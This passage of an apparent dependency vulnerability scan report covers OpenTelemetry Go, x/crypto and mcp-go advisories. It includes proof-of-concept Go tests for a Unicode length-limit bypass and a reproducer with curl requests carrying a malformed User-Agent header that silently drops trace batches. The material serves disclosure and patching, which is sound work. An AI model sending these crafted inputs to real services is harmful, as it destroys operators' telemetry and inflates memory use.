		t.Logf("CONFIRMED: event attribute not length-truncated (%d bytes > limit %d)", len(stored), limit)
	}
}
```

(The `-run` pattern above selects the three truncation cases plus the control; the fourth test function is included because it is part of the exact file that produced the output below - it compiles but is not selected by the pattern, and its output does not appear.)

`otelgo_log_truncate_test.go`:

```go
package otelpoc

import (
	"context"
	"strings"
	"sync"
	"testing"
	"unicode/utf8"

	"go.opentelemetry.io/otel/attribute"
	apisdk "go.opentelemetry.io/otel/log"
	sdklog "go.opentelemetry.io/otel/sdk/log"
)

type captureProcessor struct {
	mu   sync.Mutex
	recs []*sdklog.Record
}

func (c *captureProcessor) Enabled(context.Context, sdklog.EnabledParameters) bool { return true }

func (c *captureProcessor) OnEmit(_ context.Context, r *sdklog.Record) error {
	c.mu.Lock()
	defer c.mu.Unlock()
	clone := r.Clone()
	c.recs = append(c.recs, &clone)
	return nil
}

func (c *captureProcessor) Shutdown(context.Context) error { return nil }
func (c *captureProcessor) ForceFlush(context.Context) error {
	return nil
}

// TestOT001_FFFDOnlyStringBypassesLogLengthLimit repeats the bypass against
// the sdk/log attribute path (sdk/log/internal/attrnorm, same template).
func TestOT001_FFFDOnlyStringBypassesLogLengthLimit(t *testing.T) {
	const limit = 5
	cp := &captureProcessor{}
	lp := sdklog.NewLoggerProvider(
		sdklog.WithProcessor(cp),
		sdklog.WithAttributeValueLengthLimit(limit),
	)
	defer func() { _ = lp.Shutdown(context.Background()) }()

	logger := lp.Logger("poc")
	var r apisdk.Record
	r.SetSeverity(apisdk.SeverityInfo)
	r.AddAttributes(attribute.String("k", strings.Repeat("\uFFFD", 1000)))
	logger.Emit(context.Background(), r)

	cp.mu.Lock()
	if len(cp.recs) != 1 {
		t.Fatalf("expected 1 record, got %d", len(cp.recs))
	}
	rec := cp.recs[0]
	cp.mu.Unlock()

	stored := ""
	rec.WalkAttributes(func(kv attribute.KeyValue) bool {
		if string(kv.Key) == "k" {
			stored = kv.Value.AsString()
		}
		return true
	})
	t.Logf("sdk/log input: 1000 chars / 3000 bytes; stored: %d chars / %d bytes; limit=%d",
		utf8.RuneCountInString(stored), len(stored), limit)
	if maxBytes := 3 * limit; len(stored) > maxBytes {
		t.Fatalf("BYPASS: sdk/log WithAttributeValueLengthLimit=%d but %d bytes stored (expected <=%d)",
			limit, len(stored), maxBytes)
	}
}
```

Run:

```
go mod tidy
go test -count=1 -v -run "TestOT001_FFFDOnlyStringBypassesTraceLengthLimit|TestOT001_FFFDMixedStringOverRetains|TestOT001_ASCIIControl|TestOT001_FFFDOnlyStringBypassesLogLengthLimit" .
```

Expected output (captured against the published v1.46.0 modules; the three FAIL lines are the bypass being triggered and the PASS control proves the limit is active in the same setup; the only varying parts are the durations in parentheses and the total on the `FAIL	otelpoc` summary line):

```
=== RUN   TestOT001_FFFDOnlyStringBypassesLogLengthLimit
    otelgo_log_truncate_test.go:66: sdk/log input: 1000 chars / 3000 bytes; stored: 1000 chars / 3000 bytes; limit=5
    otelgo_log_truncate_test.go:69: BYPASS: sdk/log WithAttributeValueLengthLimit=5 but 3000 bytes stored (expected <=15)
--- FAIL: TestOT001_FFFDOnlyStringBypassesLogLengthLimit (0.00s)
=== RUN   TestOT001_FFFDOnlyStringBypassesTraceLengthLimit
    otelgo_truncate_test.go:61: input: 1000 chars / 3000 bytes; stored: 1000 chars / 3000 bytes; limit=5
    otelgo_truncate_test.go:67: BYPASS: AttributeValueLengthLimit=5 but 3000 bytes stored (expected <=15)
--- FAIL: TestOT001_FFFDOnlyStringBypassesTraceLengthLimit (0.00s)
=== RUN   TestOT001_FFFDMixedStringOverRetains
    otelgo_truncate_test.go:81: input: 106 chars / 306 bytes; stored: 105 chars / 305 bytes; limit=5
    otelgo_truncate_test.go:85: BYPASS: AttributeValueLengthLimit=5 but 105 chars / 305 bytes stored
--- FAIL: TestOT001_FFFDMixedStringOverRetains (0.00s)
=== RUN   TestOT001_ASCIIControl
    otelgo_truncate_test.go:98: input: 20 chars / 20 bytes; stored: 5 chars / 5 bytes; limit=5
--- PASS: TestOT001_ASCIIControl (0.00s)
FAIL
FAIL	otelpoc	0.059s
FAIL
```

The mixed-string case stores 105 characters for a limit of 5: the 100 U+FFFD runes (300 uncounted bytes) are all retained, plus 5 of the 6 ASCII characters.

## Impact

Applications that enable `AttributeValueLengthLimit` (or `WithAttributeValueLengthLimit` for logs) to bound attribute memory do not get that bound for values containing valid U+FFFD runes. Span and log-record attribute values are routinely derived from untrusted input (HTTP headers, request bodies, database fields), so an attacker can inflate per-span memory retention linearly, defeating the memory protection the operator explicitly enabled and accumulating increased memory usage over the span/log pipeline. Confidentiality and integrity are not affected.

## Suggested fix

In the optimistic loop, count every rune of size > 1 (including the legitimately encoded U+FFFD) and only divert size-1 invalid bytes to the slow path. Add regression cases for: pure U+FFFD strings, U+FFFD-dominated mixed strings, and a truncation point landing after a U+FFFD (the current `truncate_test.go` has no U+FFFD case).

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 1" src="https://img.shields.io/badge/M-1-fbb552"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <!-- unspecified: 0 --><strong>go.opentelemetry.io/otel/exporters/otlp/otlptrace</strong> <code>1.46.0</code> (golang)</summary>

<small><code>pkg:golang/go.opentelemetry.io/otel/exporters/otlp/otlptrace@1.46.0</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-162188?s=github&n=otlptrace&ns=go.opentelemetry.io%2Fotel%2Fexporters%2Fotlp&t=golang&vr=%3C1.48.0"><img alt="medium 6.9: CVE--2026--162188" src="https://img.shields.io/badge/CVE--2026--162188-lightgrey?label=medium%206.9&labelColor=fbb552"/></a> <i>Improper Handling of Unicode Encoding</i>

<table>
<tr><td>Affected range</td><td><code>&lt;1.48.0</code></td></tr>
<tr><td>Fixed version</td><td><code>1.48.0</code></td></tr>
<tr><td>CVSS Score</td><td><code>6.9</code></td></tr>
<tr><td>CVSS Vector</td><td><code>CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.935%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>63rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

### Summary

The OpenTelemetry Go OTLP exporters can place a string containing invalid UTF-8 into a protobuf string field. Protobuf marshaling then rejects the entire export request. In a reproduced trace configuration, an unauthenticated HTTP request supplies the malformed string through its `User-Agent` header. When the resulting span shares a batch with spans from other requests, none of the spans in that batch reach the collector. Repeated malformed requests can cause continuing trace loss while the application continues serving requests.

### Affected configuration and attacker capability

The reporter reproduced this with `go.opentelemetry.io/contrib/instrumentation/net/http/otelhttp` v0.72.0, OpenTelemetry Go SDK and OTLP/HTTP trace exporter v1.47.0, and a `BatchSpanProcessor`. The HTTP endpoint accepted requests without authentication. The attacker controls request metadata bytes, such as `User-Agent`; they need no collector credentials, application account, or cooperation from another user. Affected OTLP trace, metric, and log exporter modules and their version ranges are listed in the advisory's affected products. The same invalid-UTF-8 conversion existed in those modules, although an unauthenticated network path was reproduced only for the trace configuration.

### Reachability and root cause

At reviewed revision `opentelemetry-go-contrib` `0c76f6137a2ceea80984d55e3de165924d823f71` (otelhttp v0.72.0), [the handler records request attributes](https://github.com/open-telemetry/opentelemetry-go-contrib/blob/0c76f6137a2ceea80984d55e3de165924d823f71/instrumentation/net/http/otelhttp/handler.go#L98-L101) and [the semantic-convention code copies `User-Agent` into an attribute](https://github.com/open-telemetry/opentelemetry-go-contrib/blob/0c76f6137a2ceea80984d55e3de165924d823f71/instrumentation/net/http/otelhttp/internal/semconv/server.go#L133-L135) [without changing its bytes](https://github.com/open-telemetry/opentelemetry-go-contrib/blob/0c76f6137a2ceea80984d55e3de165924d823f71/instrumentation/net/http/otelhttp/internal/semconv/server.go#L194-L196).

At reviewed revision `opentelemetry-go` `66cfc9520e205b7d450183532772401bc2b6674c` (v1.47.0), [the trace converter writes a string attribute directly to OTLP `AnyValue.StringValue`](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlptrace/internal/tracetransform/attribute.go#L86-L89), [the OTLP/HTTP exporter calls `proto.Marshal`](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlptrace/otlptracehttp/client.go#L274-L286), and [the batch processor clears a batch even when export returns an error](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/sdk/trace/batch_span_processor.go#L298-L310). Corresponding raw-string conversions existed in the [metric](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlpmetric/otlpmetricgrpc/internal/transform/attribute.go#L81-L84) and [log](https://github.com/open-telemetry/opentelemetry-go/blob/66cfc9520e205b7d450183532772401bc2b6674c/exporters/otlp/otlplog/otlploggrpc/internal/transform/log.go#L206-L209) converters. The missing protection is valid-UTF-8 handling before protobuf serialization, rather than a collector-side failure.

### Reproduction and existing protections

The following reproducer and observed output were supplied by the reporter; the full program was not independently rerun as part of this advisory edit. It compares a clean batch, a batch containing clean and malformed requests, and a later clean batch.

1. Set up an instrumented Go program:

```go
package main

import (
	"context"
	"fmt"
	"io"
	"log"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"time"

	"go.opentelemetry.io/contrib/instrumentation/net/http/otelhttp"
	"go.opentelemetry.io/otel/exporters/otlp/otlptrace/otlptracehttp"
	sdktrace "go.opentelemetry.io/otel/sdk/trace"
)

func main() {
	// Stand-in collector: count received export requests.
	var exports atomic.Int64
	sink := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.Copy(io.Discard, r.Body)
		exports.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer sink.Close()

	ctx := context.Background()
	exp, err := otlptracehttp.New(ctx,
		otlptracehttp.WithEndpoint(strings.TrimPrefix(sink.URL, "http://")),
		otlptracehttp.WithInsecure())
	if err != nil {
		log.Fatal(err)
	}
	tp := sdktrace.NewTracerProvider(sdktrace.WithBatcher(exp,
		sdktrace.WithBatchTimeout(time.Hour))) // Flush manually for repeatability.
	defer tp.Shutdown(ctx)

	mux := http.NewServeMux()
	mux.Handle("/", otelhttp.NewHandler(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintln(w, "ok")
	}), "repro", otelhttp.WithTracerProvider(tp)))

	// Local test helper, outside instrumentation. Not for production use.
	mux.HandleFunc("/flush", func(w http.ResponseWriter, r *http.Request) {
		before := exports.Load()
		err := tp.ForceFlush(r.Context())
		fmt.Fprintf(w, "export requests=%d; error=%v\n", exports.Load()-before, err)
	})

	log.Println("listening on 127.0.0.1:18080")
	log.Fatal(http.ListenAndServe("127.0.0.1:18080", mux))
}
```

2. Build and run

```sh
go mod init otel-utf8-repro
go get go.opentelemetry.io/contrib/instrumentation/net/http/otelhttp@<!-- -->v0.72.0 \
       go.opentelemetry.io/otel/sdk@<!-- -->v1.47.0 \
       go.opentelemetry.io/otel/exporters/otlp/otlptrace/otlptracehttp@<!-- -->v1.47.0
go run .
```

3. In another terminal

```sh
base=http://127.0.0.1:18080

# Clean batch: exports successfully.
curl -fsS "$base/clean"
curl -fsS "$base/flush"

# One clean request plus one malformed request: neither span exports.
curl -fsS "$base/clean"
curl -fsS -H $'User-Agent: test-\xff' "$base/poison"
curl -fsS "$base/flush"

# Later clean batch: exports successfully again.
curl -fsS "$base/clean"
curl -fsS "$base/flush"
```

Reported results:

```
export requests=1; error=<nil>
export requests=0; error=traces export: failed to marshal request body in protobuf: string field contains invalid UTF-8
export requests=1; error=<nil>
```

The reporter observed one collector request for the first clean batch, zero for the mixed batch with `string field contains invalid UTF-8`, and one for the later clean batch. The reporter also observed the issue with `X-Forwarded-For` and a percent-encoded URL path, and reported that an attribute length limit did not prevent it. Collector authentication cannot prevent this specific failure because marshaling fails before the request is sent. Export errors are reported through the OTel error handler; a later clean batch can succeed.

### Security consequence and limits

The demonstrated impact is loss of telemetry from the poisoned batch, including spans for unrelated requests. Repeated malformed requests may keep causing batch losses. The report does not demonstrate an application request failure, disclosure of information, modification of persisted traces, collector compromise, or a tenant boundary crossing. Whether the lost traces serve a security audit function depends on the application. The historical vulnerable-version ranges in the affected-products metadata are inferred from the conversion behavior; the reporter directly tested only the versions above. The network reachability of the same weakness in the log and metric exporters was not independently reproduced.

### Fix and workaround

[The merged fix at `273e786fe2aae64cda7146a280a780677d53fb46`](https://github.com/open-telemetry/opentelemetry-go/commit/273e786fe2aae64cda7146a280a780677d53fb46) converts invalid-UTF-8 attribute and log-body string values to OTLP bytes values and replaces invalid UTF-8 in fields that must remain strings. [Release PR #9588](https://github.com/open-telemetry/opentelemetry-go/pull/9588) proposes first patched versions 1.48.0 for the stable trace and metric exporters and 0.24.0 for the experimental log exporters. Those releases are not yet published at the time of this draft.

Until patched exporter versions are available, applications can validate or normalize untrusted strings before recording them as telemetry. For the reproduced HTTP path, this must happen before `otelhttp` records request metadata. This is application-specific and may not cover values recorded by other instrumentation.

### CVSS v4.0 Base severity

**6.9 Medium** — `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N`.

The vulnerable system scored is the instrumented application together with its OpenTelemetry SDK and exporter in the reproduced network-facing configuration.

- **AV:N:** The attacker sends an HTTP request over the network.
- **AC:L:** A malformed header value is sufficient; no complex sequence is needed.
- **AT:N:** No additional prerequisite beyond the vulnerable configuration is required. Repetition can reach ordinary export batches.
- **PR:N:** The reproduced endpoint accepts the request without authentication.
- **UI:N:** No action by another human user is needed.
- **VC:N:** The report shows no information disclosure.
- **VI:N:** The demonstrated effect is omission before export, with no modification of existing telemetry records or application data shown.
- **VA:L:** Export of affected batches is interrupted, while the application continues to serve requests and later clean batches export successfully.
- **SC:N:** No subsequent-system information disclosure is shown.
- **SI:N:** No collector data modification or other subsequent-system integrity impact is shown.
- **SA:N:** The collector remains available; the affected batch never reaches it.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <img alt="unspecified: 1" src="https://img.shields.io/badge/U-1-lightgrey"/><strong>golang.org/x/crypto</strong> <code>0.58.0</code> (golang)</summary>

<small><code>pkg:golang/golang.org/x/crypto@0.58.0</code></small><br/>
<a href="https://scout.docker.com/v/GO-2026-5932?s=golang&n=crypto&ns=golang.org%2Fx&t=golang&vr=%3C0.58.1-0.20261009181718-2f1f834330b2"><img alt="unspecified : GO--2026--5932" src="https://img.shields.io/badge/GO--2026--5932-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;0.58.1-0.20261009181718-2f1f834330b2</code></td></tr>
<tr><td>Fixed version</td><td><code>0.58.1-0.20261009181718-2f1f834330b2</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

The golang.org/x/crypto/openpgp package is unsafe by design, has numerous known security issues, is not maintained, and should not be used.

If you are required to interoperate with OpenPGP systems and need a maintained package, consider github.com/ProtonMail/go-crypto/openpgp which is a maintained fork that aims to be a drop-in replacement for this package.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <img alt="unspecified: 1" src="https://img.shields.io/badge/U-1-lightgrey"/><strong>github.com/mark3labs/mcp-go</strong> <code>1.1.1</code> (golang)</summary>

<small><code>pkg:golang/github.com/mark3labs/mcp-go@1.1.1</code></small><br/>
<a href="https://scout.docker.com/v/GO-2026-6911?s=golang&n=mcp-go&ns=github.com%2Fmark3labs&t=golang&vr=%3C1.5.1-0.20261109144041-2f5b9637ea84"><img alt="unspecified : GO--2026--6911" src="https://img.shields.io/badge/GO--2026--6911-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.5.1-0.20261109144041-2f5b9637ea84</code></td></tr>
<tr><td>Fixed version</td><td><code>1.5.1-0.20261109144041-2f5b9637ea84</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In github.com/mark3labs/mcp-go/client/transport, NewStreamableHTTP, NewSSE, and NewOAuthHandler construct default http.Client instances with a nil CheckRedirect policy when no custom HTTP client (WithHTTPBasicClient, WithHTTPClient, or OAuthConfig.HTTPClient) is supplied. Additionally, SSE.handleSSEEvent validates the server-supplied endpoint event URL only against the connection's host, without verifying the scheme or port.

When an MCP or OAuth server responds with a 3xx redirect, net/http follows up to 10 http or https redirects to arbitrary origins:
- Custom headers configured via WithHTTPHeaders, WithHTTPHeaderFunc, WithHeaders, or WithHeaderFunc are copied onto requests to any redirect host.
- The Authorization header (including OAuth bearer tokens) is preserved when redirecting to the same host or a subdomain, including across port changes or https-to-http scheme downgrades.
- On 307 and 308 redirects, the request body is resent to the redirect target, exposing JSON-RPC payloads on transport requests and form bodies containing client_secret, authorization codes, or refresh tokens on OAuth token, refresh, and client registration requests.

This enables server-side request forgery (SSRF) and credential or payload disclosure.

</blockquote>
</details>
</details></td></tr>
</table>

